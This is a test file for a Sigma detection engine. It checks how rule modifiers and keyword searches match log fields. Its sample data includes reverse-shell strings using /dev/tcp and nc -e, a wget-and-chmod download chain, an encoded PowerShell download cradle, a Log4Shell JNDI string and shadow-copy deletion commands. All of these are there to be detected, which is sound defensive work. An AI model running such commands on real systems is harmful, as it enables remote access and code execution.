import { MAX_MESSAGE_LENGTH } from '@centinela/shared';
import { describe, expect, it } from 'vitest';
import { UnsupportedRuleError } from '../../src/detection/errors.js';
import { compileDetection } from '../../src/detection/sigma/compile.js';
import { encodeBase64Offsets } from '../../src/detection/sigma/encoding.js';
import { LINEAR_MS } from '../helpers/time.js';
import { fieldMatches, matches } from './helpers.js';

const cmd = (CommandLine: string) => ({ fields: { CommandLine } });

function reasonOf(key: string, value: unknown): string {
  try {
    compileDetection({ selection: { [key]: value }, condition: 'selection' });
  } catch (error) {
    if (error instanceof UnsupportedRuleError) return error.code;
    throw error;
  }
  return 'supported';
}

describe('plain values', () => {
  it('compare case-insensitively by default', () => {
    expect(
      fieldMatches('Image', 'C:\\Windows\\System32\\CMD.EXE', {
        fields: { Image: 'c:\\windows\\system32\\cmd.exe' },
      }),
    ).toBe(true);
  });

  it('honor wildcards inside the value (a backslash before * needs doubling, as in SigmaHQ)', () => {
    // YAML 'C:\\Users\\*\\AppData\\*.exe' (rundll32_udl_exec.yml writes paths this way).
    const rule = 'C:\\\\Users\\\\*\\\\AppData\\\\*.exe';
    expect(
      fieldMatches('Image', rule, { fields: { Image: 'C:\\Users\\ana\\AppData\\x.exe' } }),
    ).toBe(true);
    expect(fieldMatches('Image', rule, { fields: { Image: 'C:\\Users\\ana\\x.exe' } })).toBe(false);
    // A single backslash before * escapes it: 'C:\Users\*' is the literal text 'C:\Users*'.
    expect(fieldMatches('Image', 'C:\\Users\\*', { fields: { Image: 'C:\\Users*' } })).toBe(true);
    expect(fieldMatches('Image', 'C:\\Users\\*', { fields: { Image: 'C:\\Users\\ana' } })).toBe(
      false,
    );
  });

  it('read an escaped wildcard as a literal character', () => {
    expect(fieldMatches('CommandLine', 'a\\*b', cmd('a*b'))).toBe(true);
    expect(fieldMatches('CommandLine', 'a\\*b', cmd('axxb'))).toBe(false);
  });

  it('OR the values of a list', () => {
    expect(fieldMatches('User', ['root', 'admin'], { fields: { User: 'ADMIN' } })).toBe(true);
    expect(fieldMatches('User', ['root', 'admin'], { fields: { User: 'guest' } })).toBe(false);
  });

  it('compare numbers by their decimal string form', () => {
    expect(fieldMatches('sc-status', 404, { fields: { 'sc-status': 404 } })).toBe(true);
    expect(fieldMatches('sc-status', 404, { fields: { 'sc-status': '404' } })).toBe(true);
    expect(fieldMatches('sc-status', 404, { fields: { 'sc-status': 4040 } })).toBe(false);
  });

  it('compare booleans by their string form', () => {
    expect(fieldMatches('ssh.invalid_user', true, { fields: { 'ssh.invalid_user': true } })).toBe(
      true,
    );
    expect(fieldMatches('ssh.invalid_user', true, { fields: { 'ssh.invalid_user': false } })).toBe(
      false,
    );
  });

  it('never match a missing field with a non-null value', () => {
    expect(fieldMatches('CommandLine|contains', 'x', { fields: {} })).toBe(false);
    expect(fieldMatches('CommandLine', '*', { fields: {} })).toBe(false);
  });

  it('null matches an absent, null or empty field', () => {
    expect(fieldMatches('ParentUser', null, { fields: {} })).toBe(true);
    expect(fieldMatches('ParentUser', null, { fields: { ParentUser: null } })).toBe(true);
    expect(fieldMatches('ParentUser', null, { fields: { ParentUser: '' } })).toBe(true);
    expect(fieldMatches('ParentUser', null, { fields: { ParentUser: 'x' } })).toBe(false);
  });

  it("'' matches only the empty string", () => {
    expect(fieldMatches('ParentUser', '', { fields: { ParentUser: '' } })).toBe(true);
    expect(fieldMatches('ParentUser', '', { fields: {} })).toBe(false);
    expect(fieldMatches('ParentUser', '', { fields: { ParentUser: null } })).toBe(false);
  });

  it('null is only an absent field in a rule that has the empty text apart (S57)', () => {
    // As `win_firewall_as_add_rule.yml` does: with an empty path, only two programs are left out.
    const detection = {
      selection: { EventID: 2004 },
      filter_null: { ApplicationPath: null },
      filter_no_path: { ApplicationPath: '', ModifyingApplication: 'svchost.exe' },
      condition: 'selection and not 1 of filter_*',
    };
    const raises = (fields: Record<string, string | null>) =>
      matches(detection, { fields: { EventID: 2004, ...fields } });
    expect(raises({ ModifyingApplication: 'evil.exe' })).toBe(false);
    expect(raises({ ApplicationPath: null, ModifyingApplication: 'evil.exe' })).toBe(false);
    expect(raises({ ApplicationPath: '', ModifyingApplication: 'evil.exe' })).toBe(true);
    expect(raises({ ApplicationPath: '', ModifyingApplication: 'svchost.exe' })).toBe(false);
    expect(raises({ ApplicationPath: 'C:\\evil.exe' })).toBe(true);
    // The empty text of another field says nothing of this one, and a list has both in one.
    const other = { ...detection, filter_no_path: { ModifyingApplication: '' } };
    expect(matches(other, { fields: { EventID: 2004, ApplicationPath: '' } })).toBe(false);
    const both = { s: { ParentUser: [null, ''] }, condition: 's' };
    expect(matches(both, { fields: {} })).toBe(true);
    expect(matches(both, { fields: { ParentUser: '' } })).toBe(true);
    // Whatever the case in which the rule writes the field.
    const cased = {
      a: { parentuser: null },
      b: { ParentUser: '', User: 'x' },
      condition: 'a or b',
    };
    expect(matches(cased, { fields: { ParentUser: '' } })).toBe(false);
    // Also in a selection that is a list of maps.
    const maps = { s: [{ ParentUser: null }, { User: '', ParentUser: '' }], condition: 's' };
    expect(matches(maps, { fields: { ParentUser: '', User: 'ana' } })).toBe(false);
    expect(matches(maps, { fields: { User: 'ana' } })).toBe(true);
  });

  it('mix null with other values in a list', () => {
    expect(fieldMatches('LogonId', ['0x3e7', null], { fields: {} })).toBe(true);
    expect(fieldMatches('LogonId', ['0x3e7', null], { fields: { LogonId: '0x3E7' } })).toBe(true);
    expect(fieldMatches('LogonId', ['0x3e7', null], { fields: { LogonId: '0x1' } })).toBe(false);
  });

  it('look only at the first 32,767 characters of a value (S70)', () => {
    const behind = (letters: number) => cmd(`${'a'.repeat(letters)}needle`);
    expect(fieldMatches('CommandLine|contains', 'needle', behind(32_767 - 6))).toBe(true);
    expect(fieldMatches('CommandLine|contains', 'needle', behind(32_767 - 5))).toBe(false);
  });
});

describe('contains, startswith, endswith, all', () => {
  it('contains wraps the value in wildcards', () => {
    expect(
      fieldMatches(
        'CommandLine|contains',
        'Invoke-Mimikatz',
        cmd('powershell IEX invoke-mimikatz -x'),
      ),
    ).toBe(true);
    expect(fieldMatches('CommandLine|contains', 'Invoke-Mimikatz', cmd('powershell'))).toBe(false);
  });

  it('startswith and endswith anchor one side', () => {
    expect(
      fieldMatches('ParentImage|startswith', 'C:\\Program Files\\', {
        fields: { ParentImage: 'C:\\Program Files\\x.exe' },
      }),
    ).toBe(true);
    expect(
      fieldMatches('ParentImage|startswith', 'C:\\Program Files\\', {
        fields: { ParentImage: 'D:\\C:\\Program Files\\x.exe' },
      }),
    ).toBe(false);
    expect(
      fieldMatches('Image|endswith', '\\rundll32.exe', {
        fields: { Image: 'C:\\Windows\\System32\\RUNDLL32.EXE' },
      }),
    ).toBe(true);
    expect(
      fieldMatches('Image|endswith', '\\rundll32.exe', {
        fields: { Image: 'C:\\rundll32.exe.bak' },
      }),
    ).toBe(false);
  });

  it('contains keeps wildcards that are already there', () => {
    expect(
      fieldMatches('CommandLine|contains', '*vssadmin*delete*', cmd('vssadmin.exe delete shadows')),
    ).toBe(true);
  });

  it('all requires every value', () => {
    const key = 'CommandLine|contains|all';
    expect(fieldMatches(key, ['-path', 'dll'], cmd('register-cimprovider -path x.dll'))).toBe(true);
    expect(fieldMatches(key, ['-path', 'dll'], cmd('register-cimprovider -path x.exe'))).toBe(
      false,
    );
  });

  it('cased compares case-sensitively', () => {
    expect(fieldMatches('CommandLine|contains|cased', 'IEX', cmd('powershell IEX x'))).toBe(true);
    expect(fieldMatches('CommandLine|contains|cased', 'IEX', cmd('powershell iex x'))).toBe(false);
  });
});

describe('windash', () => {
  it('matches -, /, en dash, em dash and horizontal bar', () => {
    for (const variant of ['-', '/', '\u2013', '\u2014', '\u2015']) {
      expect(
        fieldMatches(
          'CommandLine|contains|windash',
          ' -enc ',
          cmd(`powershell ${variant}enc AAAA`),
        ),
        variant,
      ).toBe(true);
    }
    expect(
      fieldMatches('CommandLine|contains|windash', ' -enc ', cmd('powershell +enc AAAA')),
    ).toBe(false);
  });

  it('varies each option position independently', () => {
    expect(fieldMatches('CommandLine|contains|windash', ' -s -i ', cmd('psexec /s -i cmd'))).toBe(
      true,
    );
    expect(fieldMatches('CommandLine|contains|windash', ' -s -i ', cmd('psexec -s /i cmd'))).toBe(
      true,
    );
  });

  it('does not touch dashes inside words', () => {
    expect(
      fieldMatches('CommandLine|contains|windash', 'Add-MpPreference', cmd('Add/MpPreference')),
    ).toBe(false);
  });

  it('works in either order with contains', () => {
    expect(
      fieldMatches('CommandLine|windash|contains', ' -enc ', cmd('powershell /enc AAAA')),
    ).toBe(true);
  });
});

describe('re', () => {
  it('is unanchored and case-sensitive', () => {
    expect(
      fieldMatches('CommandLine|re', 'ipconfig\\s+/all', cmd('cmd /c ipconfig   /all > x')),
    ).toBe(true);
    expect(fieldMatches('CommandLine|re', 'ipconfig\\s+/all', cmd('cmd /c IPCONFIG /all'))).toBe(
      false,
    );
  });

  it('i ignores case', () => {
    expect(fieldMatches('CommandLine|re|i', 'ipconfig\\s+/all', cmd('IPCONFIG /ALL'))).toBe(true);
  });

  it('accepts the (?i) inline flag', () => {
    expect(
      fieldMatches('CommandLine|re', '(?i)\\s(-u|--user)\\s*:', cmd('curl --USER : http://x')),
    ).toBe(true);
  });

  it('m makes ^ and $ match at line breaks', () => {
    expect(fieldMatches('CommandLine|re', '^second$', cmd('first\nsecond\nthird'))).toBe(false);
    expect(fieldMatches('CommandLine|re|m', '^second$', cmd('first\nsecond\nthird'))).toBe(true);
  });

  it('s makes . match line breaks', () => {
    expect(fieldMatches('CommandLine|re', 'a.b', cmd('a\nb'))).toBe(false);
    expect(fieldMatches('CommandLine|re|s', 'a.b', cmd('a\nb'))).toBe(true);
  });

  it('ORs a list of patterns and ANDs them with all', () => {
    expect(
      fieldMatches('CommandLine|re', ['arp\\s+-a', 'route\\s+print'], cmd('route print')),
    ).toBe(true);
    expect(fieldMatches('CommandLine|re|all', ['arp', 'route'], cmd('route print'))).toBe(false);
  });

  it('runs in linear time on a classic ReDoS pattern', () => {
    const started = performance.now();
    expect(fieldMatches('CommandLine|re', '(a+)+$', cmd(`${'a'.repeat(8000)}!`))).toBe(false);
    expect(performance.now() - started).toBeLessThan(LINEAR_MS);
  });

  it('rejects patterns RE2 cannot run (backreferences, lookaround)', () => {
    expect(reasonOf('CommandLine|re', '(a)\\1')).toBe('regex:not-re2');
    expect(reasonOf('CommandLine|re', 'a(?=b)')).toBe('regex:not-re2');
    expect(reasonOf('CommandLine|re', '(?<!x)a')).toBe('regex:not-re2');
  });
});

describe('base64 and base64offset', () => {
  it('base64 matches the standard encoding, case-sensitively', () => {
    expect(fieldMatches('CommandLine|base64', 'foobar', cmd('Zm9vYmFy'))).toBe(true);
    expect(fieldMatches('CommandLine|base64|contains', 'foobar', cmd('x Zm9vYmFy y'))).toBe(true);
    expect(fieldMatches('CommandLine|base64|contains', 'foobar', cmd('x zm9vymfy y'))).toBe(false);
  });

  it('base64offset produces pySigma’s three variants', () => {
    expect(encodeBase64Offsets({ text: 'foobar', binary: false })).toEqual([
      'Zm9vYmFy',
      'Zvb2Jhc',
      'mb29iYX',
    ]);
  });

  it('base64offset|contains finds the value at every alignment', () => {
    for (const prefix of ['', 'x', 'xy', 'xyz']) {
      const encoded = Buffer.from(`${prefix}::FromBase64String(`).toString('base64');
      expect(
        fieldMatches(
          'CommandLine|base64offset|contains',
          '::FromBase64String',
          cmd(`powershell -e ${encoded}`),
        ),
        prefix,
      ).toBe(true);
    }
    expect(
      fieldMatches(
        'CommandLine|base64offset|contains',
        '::FromBase64String',
        cmd('powershell -e AAAA'),
      ),
    ).toBe(false);
  });

  it('wide (utf16le) encodes before base64, as for PowerShell -EncodedCommand', () => {
    const payload = Buffer.from(
      'IEX (New-Object Net.WebClient).DownloadString(x)',
      'utf16le',
    ).toString('base64');
    expect(
      fieldMatches(
        'CommandLine|wide|base64offset|contains',
        'New-Object',
        cmd(`powershell -enc ${payload}`),
      ),
    ).toBe(true);
    expect(
      fieldMatches(
        'CommandLine|utf16le|base64offset|contains',
        'New-Object',
        cmd(`powershell -enc ${payload}`),
      ),
    ).toBe(true);
    expect(
      fieldMatches(
        'CommandLine|base64offset|contains',
        'New-Object',
        cmd(`powershell -enc ${payload}`),
      ),
    ).toBe(false);
  });

  it('utf16be and utf16 (with byte order mark) encode as specified', () => {
    const be = Buffer.from('ab'.split('').flatMap((c) => [0, c.charCodeAt(0)])).toString('base64');
    expect(fieldMatches('CommandLine|utf16be|base64', 'ab', cmd(be))).toBe(true);
    const bom = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('ab', 'utf16le')]).toString(
      'base64',
    );
    expect(fieldMatches('CommandLine|utf16|base64', 'ab', cmd(bom))).toBe(true);
  });

  it('refuses to encode values with wildcards', () => {
    expect(reasonOf('CommandLine|base64', 'foo*')).toBe('modifier:wildcard-encoding');
    expect(reasonOf('CommandLine|contains|base64', 'foo')).toBe('modifier:wildcard-encoding');
  });
});

describe('cidr', () => {
  it('matches IPv4 addresses inside the network', () => {
    expect(
      fieldMatches('source.ip|cidr', '10.20.0.0/16', { fields: { 'source.ip': '10.20.1.5' } }),
    ).toBe(true);
    expect(
      fieldMatches('source.ip|cidr', '10.20.0.0/16', { fields: { 'source.ip': '10.21.0.1' } }),
    ).toBe(false);
  });

  it('matches IPv6 networks and IPv4-mapped addresses', () => {
    expect(
      fieldMatches('source.ip|cidr', '2001:db8::/32', { fields: { 'source.ip': '2001:db8::1' } }),
    ).toBe(true);
    expect(
      fieldMatches('source.ip|cidr', '2001:db8::/32', { fields: { 'source.ip': '2001:db9::1' } }),
    ).toBe(false);
    expect(
      fieldMatches('source.ip|cidr', '10.0.0.0/8', { fields: { 'source.ip': '::ffff:10.1.2.3' } }),
    ).toBe(true);
    expect(
      fieldMatches('source.ip|cidr', '10.0.0.0/8', { fields: { 'source.ip': '2001:db8::1' } }),
    ).toBe(false);
  });

  it('never matches a value that is not an address', () => {
    expect(
      fieldMatches('source.ip|cidr', '10.0.0.0/8', { fields: { 'source.ip': 'gateway.example' } }),
    ).toBe(false);
    expect(
      fieldMatches('source.ip|cidr', '10.0.0.0/8', { fields: { 'source.ip': '0x0a.1' } }),
    ).toBe(false);
  });

  it('rejects an invalid network in the rule', () => {
    expect(reasonOf('source.ip|cidr', '10.0.0.0/33')).toBe('modifier:cidr-value');
  });

  it('rejects a network whose address is not written as one, instead of reading another', () => {
    // `010` was read as the octal for 8, so 192.168.010.0/24 was 192.168.8.0/24, and `10/8`
    // was 0.0.0.10/8. pySigma refuses these as well.
    for (const network of [
      '192.168.010.0/24',
      '010.0.0.0/8',
      '10/8',
      '10.0.0/8',
      '0x0a.0.0.0/8',
      '10.0.0.0/8/9',
      '10.0.0.0/',
    ]) {
      expect(reasonOf('source.ip|cidr', network), network).toBe('modifier:cidr-value');
    }
    const inside = { fields: { 'source.ip': '192.168.10.7' } };
    expect(fieldMatches('source.ip|cidr', '192.168.10.0/24', inside)).toBe(true);
    expect(fieldMatches('source.ip|cidr', ' 192.168.10.0/24 ', inside)).toBe(true);
    expect(
      fieldMatches('source.ip|cidr', '2001:DB8::/32', { fields: { 'source.ip': '2001:db8::1' } }),
    ).toBe(true);
  });

  it('an address alone is the network that has only that one (S57)', () => {
    const isIn = (network: string | string[], address: string) =>
      fieldMatches('source.ip|cidr', network, { fields: { 'source.ip': address } });
    expect(isIn('10.20.1.5', '10.20.1.5')).toBe(true);
    expect(isIn('10.20.1.5', '10.20.1.50')).toBe(false);
    expect(isIn('2001:DB8::1', '2001:db8:0::1')).toBe(true);
    expect(isIn('2001:db8::1', '2001:db8::2')).toBe(false);
    expect(isIn(['10.0.0.0/8', '192.0.2.7'], '192.0.2.7')).toBe(true);
    expect(reasonOf('source.ip|cidr', '10.20.1')).toBe('modifier:cidr-value');
    expect(reasonOf('source.ip|cidr', 'gateway')).toBe('modifier:cidr-value');
  });

  it('a network of IPv4 that is written as IPv6 has the same addresses (S57)', () => {
    const isIn = (network: string, address: string) =>
      fieldMatches('source.ip|cidr', network, { fields: { 'source.ip': address } });
    for (const network of ['::ffff:10.0.0.0/104', '::ffff:a00:0/104', '10.0.0.0/8']) {
      expect(isIn(network, '10.1.2.3'), network).toBe(true);
      expect(isIn(network, '::ffff:10.1.2.3'), network).toBe(true);
      expect(isIn(network, '11.1.2.3'), network).toBe(false);
      expect(isIn(network, '2001:db8::1'), network).toBe(false);
    }
    expect(isIn('::ffff:10.1.2.3', '10.1.2.3')).toBe(true);
    // All of IPv4, and a network that is wider than that is one of IPv6.
    expect(isIn('::ffff:0:0/96', '203.0.113.9')).toBe(true);
    expect(isIn('::/0', '203.0.113.9')).toBe(false);
    expect(isIn('::/0', '2001:db8::1')).toBe(true);
  });
});

describe('exists', () => {
  it('asks only whether the field is there, with a value or without', () => {
    expect(fieldMatches('Hashes|exists', true, { fields: { Hashes: 'MD5=1' } })).toBe(true);
    expect(fieldMatches('Hashes|exists', true, { fields: { Hashes: null } })).toBe(true);
    expect(fieldMatches('Hashes|exists', false, { fields: { Hashes: '' } })).toBe(false);
    expect(fieldMatches('Hashes|exists', false, { fields: {} })).toBe(true);
    expect(fieldMatches('Hashes|exists', false, { fields: { Hashes: 'MD5=1' } })).toBe(false);
  });

  it('requires a boolean', () => {
    expect(reasonOf('Hashes|exists', 'yes')).toBe('modifier:exists-value');
  });
});

describe('numeric comparisons', () => {
  const at = (value: number | string) => ({ fields: { count: value } });

  it('lt, lte, gt and gte at their boundaries', () => {
    expect(fieldMatches('count|lt', 10, at(9))).toBe(true);
    expect(fieldMatches('count|lt', 10, at(10))).toBe(false);
    expect(fieldMatches('count|lte', 10, at(10))).toBe(true);
    expect(fieldMatches('count|gt', 10, at(10))).toBe(false);
    expect(fieldMatches('count|gt', 10, at(11))).toBe(true);
    expect(fieldMatches('count|gte', 10, at(10))).toBe(true);
    expect(fieldMatches('count|gte', 10, at(9))).toBe(false);
  });

  it('read numeric strings and never match other values', () => {
    expect(fieldMatches('count|gte', 10, at('42'))).toBe(true);
    expect(fieldMatches('count|gte', 10, at('forty-two'))).toBe(false);
    expect(fieldMatches('count|gte', 10, { fields: {} })).toBe(false);
  });

  it('require a number in the rule', () => {
    expect(reasonOf('count|gt', 'ten')).toBe('modifier:numeric-value');
  });
});

describe('fieldref', () => {
  it('compares with another field, ignoring case', () => {
    expect(
      fieldMatches('User|fieldref', 'ParentUser', {
        fields: { User: 'ANDES\\Ana', ParentUser: 'andes\\ana' },
      }),
    ).toBe(true);
    expect(
      fieldMatches('User|fieldref', 'ParentUser', {
        fields: { User: 'ANDES\\ana', ParentUser: 'ANDES\\bob' },
      }),
    ).toBe(false);
  });

  it('never matches when either field is missing', () => {
    expect(fieldMatches('User|fieldref', 'ParentUser', { fields: { User: 'x' } })).toBe(false);
    expect(fieldMatches('User|fieldref', 'ParentUser', { fields: { ParentUser: 'x' } })).toBe(
      false,
    );
  });
});

describe('fieldref with a place', () => {
  const event = { fields: { CommandLine: 'run C:\\Temp\\A.exe now', Image: 'c:\\temp\\a.exe' } };

  it('looks for what the other field says at the beginning, at the end or anywhere', () => {
    expect(fieldMatches('CommandLine|fieldref|contains', 'Image', event)).toBe(true);
    expect(fieldMatches('CommandLine|fieldref|startswith', 'Image', event)).toBe(false);
    expect(fieldMatches('CommandLine|fieldref|endswith', 'Image', event)).toBe(false);
    const both = { fields: { Path: 'C:\\Temp\\a.exe', Folder: 'c:\\temp', Name: 'A.EXE' } };
    expect(fieldMatches('Path|fieldref|startswith', 'Folder', both)).toBe(true);
    expect(fieldMatches('Path|fieldref|endswith', 'Name', both)).toBe(true);
  });

  it('does not find a field that is empty or that is not there', () => {
    const empty = { fields: { CommandLine: 'x', Image: '' } };
    expect(fieldMatches('CommandLine|fieldref|contains', 'Image', empty)).toBe(false);
    expect(fieldMatches('CommandLine|fieldref|contains', 'Other', empty)).toBe(false);
  });

  it('takes one place, and no other change of the value', () => {
    expect(reasonOf('A|fieldref|contains|endswith', 'B')).toBe('modifier:incompatible');
    expect(reasonOf('A|fieldref|base64', 'B')).toBe('modifier:incompatible');
  });
});

describe('neq', () => {
  const user = (name: string) => ({ fields: { User: name } });

  it('is the opposite of the rest of the item, whatever it is', () => {
    expect(fieldMatches('User|neq', 'root', user('ROOT'))).toBe(false);
    expect(fieldMatches('User|neq', 'root', user('ana'))).toBe(true);
    expect(fieldMatches('User|neq', ['root', 'ana'], user('ana'))).toBe(false);
    expect(fieldMatches('User|neq', ['root', 'ana'], user('bob'))).toBe(true);
    expect(fieldMatches('User|contains|neq', 'svc-', user('svc-backup'))).toBe(false);
    expect(fieldMatches('User|re|neq', '^svc-', user('ana'))).toBe(true);
    const same = { fields: { User: 'Ana', Target: 'ana' } };
    expect(fieldMatches('User|fieldref|neq', 'Target', same)).toBe(false);
    expect(
      fieldMatches('User|neq|fieldref', 'Target', { fields: { User: 'a', Target: 'b' } }),
    ).toBe(true);
  });

  it('takes a field that is not there for a different one, as pySigma does', () => {
    expect(fieldMatches('User|neq', 'root', { fields: {} })).toBe(true);
  });

  it('is not for keywords', () => {
    expect(reasonOf('|neq', 'root')).toBe('modifier:keyword');
  });
});

describe('the parts of a date', () => {
  const at = (UtcTime: string | number) => ({ fields: { UtcTime } });

  it.each([
    ['minute', 15],
    ['hour', 22],
    ['day', 23],
    ['week', 52],
    ['month', 12],
    ['year', 2026],
  ])('%s', (unit, number) => {
    for (const text of [
      '2026-12-23 22:15:19.720',
      '2026-12-23T22:15:19Z',
      '2026-12-23T22:15-05:00',
    ]) {
      expect(fieldMatches(`UtcTime|${unit}`, number, at(text))).toBe(true);
      expect(fieldMatches(`UtcTime|${unit}`, number - 1, at(text))).toBe(false);
    }
  });

  it('counts the weeks as ISO 8601 does', () => {
    expect(fieldMatches('UtcTime|week', 53, at('2027-01-01'))).toBe(true);
    expect(fieldMatches('UtcTime|week', 1, at('2027-01-04'))).toBe(true);
    expect(fieldMatches('UtcTime|week', 1, at('2024-12-30'))).toBe(true);
  });

  it('can be compared, as in a night', () => {
    expect(fieldMatches('UtcTime|hour|gte', 22, at('2026-12-23 22:15:19'))).toBe(true);
    expect(fieldMatches('UtcTime|hour|lt', 6, at('2026-12-23 22:15:19'))).toBe(false);
  });

  it('is not in what is not a date, or does not say it', () => {
    for (const other of ['2026-12-23', 'at 22:15', '1798064119', 1798064119, '']) {
      expect(fieldMatches('UtcTime|hour', 22, at(other))).toBe(false);
    }
    expect(fieldMatches('UtcTime|hour', 22, { fields: {} })).toBe(false);
  });

  it('is not in a text that has the shape of a date and is none', () => {
    // `2026-13-01` said month 13, which `month|gte: 12` took, and `24:00` said hour 24.
    for (const [unit, text] of [
      ['month', '2026-13-01 10:00:00'],
      ['day', '2026-02-30 10:00:00'],
      ['day', '2027-02-29 10:00:00'],
      ['week', '2026-00-10 10:00:00'],
      ['hour', '2026-12-23 24:00:00'],
      ['minute', '2026-12-23 22:60:00'],
      ['minute', '2026-12-23 22:15:61'],
      ['hour', '2026-12-23T22:15:19+25:00'],
    ] as const) {
      expect(fieldMatches(`UtcTime|${unit}|gte`, 1, at(text)), text).toBe(false);
    }
    expect(fieldMatches('UtcTime|day', 29, at('2028-02-29 10:00:00'))).toBe(true);
    expect(fieldMatches('UtcTime|minute', 59, at('2026-12-31T23:59:60Z'))).toBe(true);
    expect(fieldMatches('UtcTime|hour', 22, at('2026-12-23T22:15:19+14:00'))).toBe(true);
    expect(fieldMatches('UtcTime|week', 1, at('0099-01-01'))).toBe(true);
  });

  it('needs a number that it can be', () => {
    expect(reasonOf('UtcTime|hour', 24)).toBe('modifier:time-value');
    expect(reasonOf('UtcTime|month', 0)).toBe('modifier:time-value');
    expect(reasonOf('UtcTime|day', 'monday')).toBe('modifier:time-value');
    expect(reasonOf('UtcTime|hour|gte|lt', 5)).toBe('modifier:incompatible');
  });
});

describe('unsupported modifiers', () => {
  it('expand', () => {
    expect(reasonOf('CommandLine|expand', '%placeholder%')).toBe('modifier:expand');
  });

  it('unknown names, including regex flags without re', () => {
    expect(reasonOf('CommandLine|contains|frobnicate', 'x')).toBe('modifier:unknown');
    expect(reasonOf('CommandLine|i', 'x')).toBe('modifier:unknown');
  });

  it('type modifiers after a transform, and transforms after a type modifier', () => {
    expect(reasonOf('CommandLine|contains|re', 'x')).toBe('modifier:incompatible');
    expect(reasonOf('CommandLine|re|contains', 'x')).toBe('modifier:incompatible');
    expect(reasonOf('source.ip|cidr|cased', '10.0.0.0/8')).toBe('modifier:incompatible');
  });
});

describe('keywords', () => {
  it('search the message for any value, case-insensitively', () => {
    const detection = {
      keywords: ['bash -i >& /dev/tcp/', 'nc -e /bin/sh '],
      condition: 'keywords',
    };
    expect(
      matches(detection, {
        message: 'COMMAND=/usr/bin/bash -c BASH -I >& /dev/tcp/203.0.113.77/4444',
      }),
    ).toBe(true);
    expect(matches(detection, { message: 'COMMAND=/usr/bin/systemctl restart nginx' })).toBe(false);
  });

  it('honor wildcards inside a keyword', () => {
    const detection = { keywords: ['wget * chmod'], condition: 'keywords' };
    expect(matches(detection, { message: 'cd /tmp; wget http://x/y; chmod +x y' })).toBe(true);
  });

  it("'|all' requires every keyword", () => {
    const detection = {
      keywords: { '|all': ['bash -c /bin/bash', '&/dev/tcp/'] },
      condition: 'keywords',
    };
    expect(matches(detection, { message: 'bash -c /bin/bash -i >&/dev/tcp/1.2.3.4/80' })).toBe(
      true,
    );
    expect(matches(detection, { message: 'bash -c /bin/bash -i' })).toBe(false);
  });

  it('search the fields too when only the beginning of the line is kept (S70)', () => {
    const detection = {
      keywords: { '|all': ['jndi:ldap', 'sqlmap'] },
      condition: 'keywords',
    };
    const fields = { 'cs-user-agent': '${jndi:ldap://203.0.113.9/a}', 'cs-referer': 'sqlmap' };
    const line = 'x'.repeat(MAX_MESSAGE_LENGTH);
    expect(matches(detection, { message: line, fields })).toBe(true);
    // A line that is whole says it all, and what a field says besides was not in it.
    expect(matches(detection, { message: line.slice(1), fields })).toBe(false);
    expect(matches(detection, { message: line, fields: { 'cs-referer': 'sqlmap' } })).toBe(false);
  });

  it('say the same whatever the order of the fields is, which PostgreSQL changes (S70)', () => {
    const detection = { keywords: ['one*two'], condition: 'keywords' };
    const message = 'x'.repeat(MAX_MESSAGE_LENGTH);
    expect(matches(detection, { message, fields: { a: 'one', b: 'two' } })).toBe(true);
    expect(matches(detection, { message, fields: { b: 'two', a: 'one' } })).toBe(true);
    expect(matches(detection, { message, fields: { b: 'one', a: 'two' } })).toBe(false);
    expect(matches(detection, { message, fields: { a: 'two', b: 'one' } })).toBe(false);
  });

  it('accept a single keyword and numbers', () => {
    expect(
      matches(
        { keywords: 'GID=27,', condition: 'keywords' },
        { message: 'new user: name=x, UID=1001, GID=27, home=/h' },
      ),
    ).toBe(true);
    expect(
      matches({ keywords: [4444], condition: 'keywords' }, { message: 'connect to 4444' }),
    ).toBe(true);
  });
});
